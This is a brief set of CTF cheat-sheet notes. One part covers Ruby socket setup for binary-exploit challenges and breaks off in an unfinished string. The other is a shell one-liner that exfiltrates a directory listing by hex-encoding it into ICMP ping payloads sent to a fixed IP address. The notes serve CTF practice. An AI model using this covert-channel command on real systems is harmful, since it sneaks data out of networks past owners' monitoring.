#Quick notes for CTF 

###Setting up sockets for those crazy binary exploit challenges: 

**Ruby**

    require 'socket'

     s = TCPSocket.new('host', port)

     # Read in bytes
     s.recv(1024)

     # Send data
     s.puts("Sploit 

###Extracting data via ping
    Take the directory listing, convert the stdout to hex via xxd, and read in 16 bytes, send over icmp.
    ls -la | xxd -p -c 16 | while read line; do ping -p $line -c 1 -q 192.168.0.15; done
